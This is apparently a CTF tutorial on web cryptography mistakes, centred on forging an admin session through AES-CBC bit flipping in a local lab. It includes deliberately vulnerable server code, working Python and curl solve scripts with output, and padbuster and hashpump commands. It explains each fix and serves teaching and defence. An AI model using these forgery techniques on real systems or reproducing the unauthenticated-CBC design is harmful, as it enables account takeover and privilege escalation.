# Web Cryptography Mistakes

> **Category:** Web · Advanced · **Difficulty:** Intermediate → Advanced · **Lab demo:** `solves/s42_cbc.py` (verified ✔, AES-CBC via pycryptodome)
> **Related:** [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [27 JWT](../../challenge-types/jwt-vulnerabilities/README.md) · Cryptography: ECB/CBC/CTR/GCM, Padding oracle, Hash length extension, Nonce reuse
> **Practice first:** exercise W42 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** Web apps that encrypt or sign data themselves (cookies, tokens, "secure" URLs) and get the construction wrong: encryption without integrity (CBC bit flipping), ECB block reordering, padding oracles, `hash(secret + data)` length extension, reused nonces in CTR/GCM, non-constant-time comparisons.
- **Objective:** Forge or modify protected data (`role=admin`) or decrypt it, without the key.
- **Concepts:** Block cipher modes, the difference between confidentiality and integrity, malleability.
- **Why organisers use it:** It bridges web and crypto, and is common in CTFs.
- **Difficulty:** Intermediate (bit flipping, ECB cut-and-paste) to Advanced (padding oracle, length extension).

## Recognition
- **Token properties:**
  - hex/base64 whose decoded length is a **multiple of 16** → AES block cipher (8 → DES/3DES).
  - **Identical 16-byte blocks** for identical plaintext blocks → **ECB**.
  - The first 16 bytes change every login while the length stays fixed → **CBC with a random IV** prefix.
  - The length grows exactly with the input (no padding to 16) → stream mode (CTR/GCM/ChaCha).
  - `sig = sha256(secret || data)` style MACs (hex 64 next to data) → length extension.
- **Behaviour:** Different errors for "bad padding" and "bad data" → padding oracle. Modifying a byte changes **one** field's value predictably → malleable (CBC/CTR without a MAC).
- **Descriptions:** "Our cookies are AES-encrypted, so they're tamper-proof", "Military-grade encryption".

## Prerequisites
- **Essential: CBC decryption.** `P[i] = Decrypt(C[i]) XOR C[i-1]`, with `C[-1] = IV`. So flipping a bit in `C[i-1]` (or the IV, for block 0) flips **the same bit** in `P[i]`, without needing the key. To change known plaintext `old` to `new` at offset `k`: `C[i-1][k] ^= old[k] ^ new[k]`. Modifying `C[i-1]` scrambles `P[i-1]` entirely, so prefer the IV (block 0) or a block whose garbling doesn't matter.
- **Essential:** **Encryption ≠ integrity.** Without a MAC (HMAC, or an AEAD like GCM), ciphertext can be modified.
- **Helpful:**
  - **ECB:** each block is encrypted independently, so you can cut and paste blocks from different tokens (e.g. align `admin` + padding into its own block, then splice it in).
  - **Padding oracle (CBC + PKCS#7):** an oracle saying whether padding is valid lets you decrypt any block in ≤256 requests per byte, and also encrypt arbitrary plaintext.
  - **Length extension:** for MD5/SHA-1/SHA-256, `H(secret || m)` lets you compute `H(secret || m || pad || ext)` without the secret (`hashpump`, `hlextend`).
- **Advanced:** CTR/GCM nonce reuse (XOR of two ciphertexts = XOR of plaintexts; GCM auth-key recovery); timing attacks on byte-by-byte comparisons.

## Tools
| Tool | Use | Note |
|---|---|---|
| Python + pycryptodome | Build and test attacks locally | `pip install pycryptodome` |
| CyberChef | XOR/hex manipulation | — |
| padbuster / `padding-oracle` (python) | Padding oracle automation | `padbuster URL COOKIE 16 -cookies "auth=COOKIE"` |
| hashpump / hlextend | Length extension | `hashpump -s SIG -d DATA -a ';admin=1' -k KEYLEN` |
| `http_inspector.py` | Flags hex cookies that are a multiple of 16 bytes | — |

### Scripts and automation
- **Generic CBC bit-flip helper:**
  ```python
  def cbc_flip(token: bytes, block_index: int, offset: int, old: bytes, new: bytes) -> bytes:
      """Change plaintext block `block_index` at `offset` from old to new by editing the previous
      ciphertext block (or the IV when block_index == 0). Token layout: IV || C0 || C1 ..."""
      t = bytearray(token)
      base = block_index * 16            # position of the block *before* the target (IV is at 0)
      for i, (a, b) in enumerate(zip(old, new)):
          t[base + offset + i] ^= a ^ b
      return bytes(t)
  ```
- **ECB detector:** `len(set(ct[i:i+16] for i in range(0,len(ct),16))) < len(ct)//16` (repeated blocks).

## Solving workflow
1. **Characterise the token:** decode it; note its length, length mod 16, whether the prefix changes per login (IV), and how its length changes with input length.
2. **Learn the plaintext format:** often shown in the challenge, error messages, or source. Otherwise infer it by varying your input (username length shifts block boundaries).
3. **Choose the attack by mode:**
   - CBC, no MAC, known plaintext position → **bit flip** (IV for block 0).
   - ECB → **block cut-and-paste** (align your chosen block).
   - Padding errors distinguishable → **padding oracle**.
   - `H(secret||data)` → **length extension**.
   - CTR/GCM with a reused nonce → **XOR plaintexts**.
4. **Compute the forged token** in Python, then send it.
5. **Handle side effects:** scrambled blocks may break parsing. Choose positions so the scrambled block is ignored or lands in a free-text field.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Sessions are AES-128-CBC encrypted with a random IV. Without our key you can't change your role. Format: `role=guest;user=<name>;ts=<n>`."* Target: `http://localhost:5000/crypto/login` → cookie; `/crypto/whoami`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/advanced.py:crypto_whoami -->
_Vulnerable code: `challenges/web/scripts/lab/routes/advanced.py`_

```python
@bp.get("/crypto/whoami")
def crypto_whoami():
    try:
        raw = bytes.fromhex(request.cookies.get("enc_session", ""))
        pt = unpad(AES.new(KEY42, AES.MODE_CBC, raw[:16]).decrypt(raw[16:]), 16)
    except Exception:
        return {"error": "bad session"}, 400
    fields = dict(kv.split(b"=", 1) for kv in pt.split(b";") if b"=" in kv)
    role = fields.get(b"role", b"").decode(errors="replace")
    out = {"role": role}
    if role == "admin":
        out["flag"] = FLAGS["42"]
    return out
```
<!-- END lab-source routes/advanced.py:crypto_whoami -->

**Solve script:**
<!-- BEGIN demo-code s42 -->
_File: `challenges/web/scripts/lab/solves/s42_cbc.py`_

```python
"""42 Web crypto mistake: AES-CBC session cookie with no MAC. Flipping bits in the IV flips
the same bits in the first plaintext block, so 'role=guest' becomes 'role=admin'."""
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
info = s.get(f"{BASE}/crypto/login", params={"user": "player"}).json()
show("login", info)
cookie = bytes.fromhex(s.cookies["enc_session"])
show("cookie length", f"{len(cookie)} bytes = 16 IV + {len(cookie) - 16} ciphertext (multiple of 16 -> block cipher)")
show("whoami", s.get(f"{BASE}/crypto/whoami").json())

step("Block 0 plaintext = 'role=guest;user=' (16 bytes). 'guest' sits at offsets 5..9")
step("P0 = Decrypt(C0) XOR IV  ->  new_IV = IV XOR old XOR new")
iv = bytearray(cookie[:16])
for i, (a, b) in enumerate(zip(b"guest", b"admin")):
    iv[5 + i] ^= a ^ b
forged = (bytes(iv) + cookie[16:]).hex()
r = requests.get(f"{BASE}/crypto/whoami", cookies={"enc_session": forged})
show("forged whoami", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s42 -->

**Actual output:**
<!-- BEGIN demo-output s42 -->
```text
$ python3 solves/s42_cbc.py
login: {'note': 'session cookie set', 'plaintext_format': 'role=guest;user=<name>;ts=<n>'}
    cookie length: 64 bytes = 16 IV + 48 ciphertext (multiple of 16 -> block cipher)
    whoami: {'role': 'guest'}
[*] Block 0 plaintext = 'role=guest;user=' (16 bytes). 'guest' sits at offsets 5..9
[*] P0 = Decrypt(C0) XOR IV  ->  new_IV = IV XOR old XOR new
    forged whoami: {'flag': 'FLAG{cbc_bitflip_made_me_admin}', 'role': 'admin'}
[+] FLAG: FLAG{cbc_bitflip_made_me_admin}
```
<!-- END demo-output s42 -->

**Interpretation:** The cookie is 64 bytes = 16 (IV) + 48 (three AES blocks). Block 0 of the plaintext is exactly `role=guest;user=` (16 bytes), with `guest` at offsets 5–9. Because `P0 = D(C0) ⊕ IV`, XORing `IV[5..9]` with `"guest" ⊕ "admin"` turns the decrypted text into `role=admin;user=`. No other block is affected, since only the IV changed. The server decrypted, parsed `role=admin`, and returned the flag.

**Why it works:** CBC provides confidentiality only; it's malleable. The server never verified integrity. Fix: an AEAD mode (AES-GCM, ChaCha20-Poly1305), or encrypt-then-MAC with HMAC verified *before* decryption. Better still, use a vetted library (itsdangerous, Fernet).

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s42 -->
_File: `challenges/web/scripts/lab/solves/s42_cbc.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 42 AES-CBC bit flipping from a Kali terminal: the cookie is hex(IV || ciphertext); XOR IV bytes 5-9 with
# "guest" XOR "admin" (python3 one-liner for the byte math) and resend with curl.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; J=/tmp/wk/w42.jar; rm -f $J
curl -s -c $J "$T/crypto/login?user=player" | jq -c .
c=$(awk '$6=="enc_session"{print $7}' $J); echo "[*] cookie: ${#c} hex chars = $(( ${#c} / 2 )) bytes (16 IV + blocks)"
curl -s -b $J $T/crypto/whoami | jq -c .
forged=$(python3 -c "
c = bytearray.fromhex('$c')
for i, (a, b) in enumerate(zip(b'guest', b'admin')): c[5 + i] ^= a ^ b
print(c.hex())")
curl -s -b "enc_session=$forged" $T/crypto/whoami | tee /tmp/wk/w42; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w42 | head -1)"
```
<!-- END demo-kali s42 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s42 -->
```text
$ bash solves/s42_cbc.sh
{"note":"session cookie set","plaintext_format":"role=guest;user=<name>;ts=<n>"}
[*] cookie: 128 hex chars = 64 bytes (16 IV + blocks)
{"role":"guest"}
{"flag":"FLAG{cbc_bitflip_made_me_admin}","role":"admin"}

[+] FLAG: FLAG{cbc_bitflip_made_me_admin}
```
<!-- END demo-kali-output s42 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Flipping the wrong block:** to change plaintext block *i*, edit ciphertext block *i−1* (or the IV for *i = 0*).
- **Forgetting the IV is part of the cookie** (usually prefixed). Find it by checking whether the first 16 bytes change per login.
- **Garbled block breaks parsing** (e.g. produces `;` or `=`). Choose a different alignment by changing your username length.
- **Encoding layers:** cookie hex vs base64 vs URL-encoded base64. Decode correctly before editing.
- **Dead end:** a MAC or AEAD is verified (any change gives "invalid"). Look for key leaks or a padding/timing oracle.

### Advanced techniques and variations
- **ECB cut-and-paste:** register a username that puts `admin\x0b\x0b…` (valid PKCS#7) in its own block, then splice that block over the role block of another token.
- **Padding oracle → arbitrary encryption:** forge `role=admin` from scratch by working backwards from a chosen last block.
- **Length extension:** `sig=sha256(SECRET + "user=guest")` → append `&role=admin` with hashpump (try key lengths 8–64).
- **Byte-at-a-time ECB decryption** when your input is placed before a secret in the same encryption.

## Quick reference
| | |
|---|---|
| **Recognise** | hex/b64 cookie, length % 16 == 0; "AES-encrypted"; changing prefix = IV |
| **First 3 actions** | decode & measure length/blocks · learn plaintext layout · pick attack by mode (flip/ECB/oracle/length-ext) |
| **Tools** | Python+pycryptodome, padbuster, hashpump, CyberChef |
| **Key formula** | CBC: `C[i-1][k] ^= old[k] ^ new[k]` (IV for block 0) |
| **Next steps** | forged token → admin endpoint |
| **Pitfalls** | wrong block, missing IV, garbled-block parsing, encoding layers |
